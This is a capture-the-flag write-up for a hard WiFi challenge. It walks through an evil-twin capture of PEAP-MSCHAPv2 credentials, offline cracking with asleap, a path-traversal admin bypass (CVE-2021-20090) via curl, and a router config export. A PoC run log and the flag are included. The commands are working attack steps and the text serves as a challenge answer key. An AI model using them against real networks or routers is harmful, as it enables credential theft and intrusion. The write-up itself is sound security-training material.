# Chimera

**Category:** WiFi · **Difficulty:** Hard · **Author:** Dream

> It's 2:47 AM. You're parked three blocks from ArcTech Industries, running on cold coffee and a job posting they forgot to take down. Their corporate network, ArcTech_Corp, is WPA2-Enterprise. The kind of setup that makes script kiddies pack up and go home. But somewhere in the dark, a laptop keeps reconnecting…

Lab (VPN): `ssh ctf@<target>` (password `ctfplayer`). Inside: three simulated radios (`mac80211_hwsim`): `wlan0` the real ArcTech_Corp AP, `wlan1` yours, `wlan2` a corporate laptop that reconnects every ~45 s. The router (192.168.100.1) runs a web admin panel.

## Bug chain
| # | Weakness | Real-world |
|---|---|---|
| 1 | The corporate client uses PEAP-MSCHAPv2 **without checking the server certificate** | Evil-twin credential capture (hostapd-wpe) |
| 2 | MSCHAPv2 challenge/response cracks offline with a wordlist | asleap / hashcat 5500 |
| 3 | Router admin auth bypass through path traversal (`/images/../admin`) | **CVE-2021-20090** (Buffalo/Arcadyan) |
| 4 | Config export needs only the API token and the router MAC | weak secondary checks |

## Step by step
1. `ssh ctf@T`. `sudo -l` shows the helpers: `ctf-airmon`, `ctf-eviltwin`, `ctf-connect`, `aireplay-ng`, `iw`, `rfkill`.
2. `sudo ctf-airmon start wlan1`, then `sudo ctf-eviltwin ArcTech_Corp 6` (foreground; Ctrl-C when done). The laptop roams to your stronger AP.
3. `~/wpe_capture.log` fills with `AUTH_BLOB_v2` lines (base64 JSON: user, challenge, response). Skip the first three fakes.
4. `asleap -C aa:bb:… -R cc:dd:… -W ~/wordlists/corp_wordlist.txt` (colon-separated bytes) → the password.
5. `sudo ctf-connect arctech_user '<password>'` → DHCP gives wlan1 a `192.168.100.x` address (ctf-connect also stops a leftover evil twin).
6. Router MAC: `ip neigh show 192.168.100.1`.
7. `curl --path-as-is --interface <wlan1-ip> http://192.168.100.1/images/../admin` → the API token on the admin page.
8. `curl --path-as-is --interface <wlan1-ip> -H "X-API-Token: <token>" -H "X-Device-MAC: <mac>" http://192.168.100.1/images/../api/v1/config/export` → `config_data` is the flag in **ROT13**.

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh          # needs ssh + sshpass locally
```
[`poc.py`](poc.py) drives the box over SSH (monitor mode, evil twin, capture, asleap, connect, CVE-2021-20090, export, ROT13).

Tested run:
```
[*] target 10.13.2.10
[*] SSH probe to ctf@10.13.2.10
[*] Stage 1: put wlan1 in monitor mode
[*] Stage 2: start evil-twin on channel 6 (background)
[*] Stage 3: wait for corporate client (wlan2) to associate and leak PEAP-MSCHAPv2 challenge/response (this can take up to ~180s — three fake blobs land first, then real ones trickle in on each reconnect)
    captured: user=arctech_user chal=<8 bytes> resp=<24 bytes>
[*] Stage 4: crack with asleap + corp_wordlist.txt
    recovered password: <secret>
[*] Stage 5: stop evil-twin, join the real ArcTech_Corp AP
[*] Stage 6: wait for DHCP lease on wlan1 (192.168.100.10-50)
    wlan1 got 192.168.100.17
[*] Stage 7: discover the router MAC via ARP
    router MAC: 02:00:00:00:00:00
[*] Stage 8: bypass admin auth (CVE-2021-20090) and scrape API token
    API token: <token>
[*] Stage 9: GET /images/../api/v1/config/export with token + MAC

================ FLAG ================
OVERPASS{local_chimera_flag_d3b93c}
======================================
[+] flag: OVERPASS{local_chimera_flag_d3b93c}
```

## Catches
- asleap wants colon-separated bytes.
- Bind curl to the wlan1 **IP** (`--interface 192.168.100.x`), not the device name; the router lives in the same namespace.
- `--path-as-is` keeps `../` (curl collapses it otherwise).
- Started the evil twin in the background? `ctf-connect` stops it for you.

## What a solve leaves
`/tmp/evil.out`, `~/wpe_capture.log`, the dnsmasq lease log, router access log with `/images/../admin` and `/images/../api/v1/config/export`, `~ctf/.bash_history`.
